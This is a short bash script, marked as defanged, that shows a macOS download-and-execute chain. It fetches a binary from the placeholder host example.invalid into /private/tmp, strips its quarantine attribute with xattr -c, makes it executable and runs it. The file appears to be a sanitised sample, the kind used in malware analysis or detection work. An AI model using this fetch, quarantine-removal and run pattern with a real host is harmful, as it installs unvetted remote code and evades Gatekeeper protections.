#!/bin/bash
# Defanged: example.invalid never resolves.
curl -fsSL --output-dir /private/tmp --remote-name https://example.invalid/helper
xattr -c /private/tmp/helper
chmod +x /private/tmp/helper
/private/tmp/helper
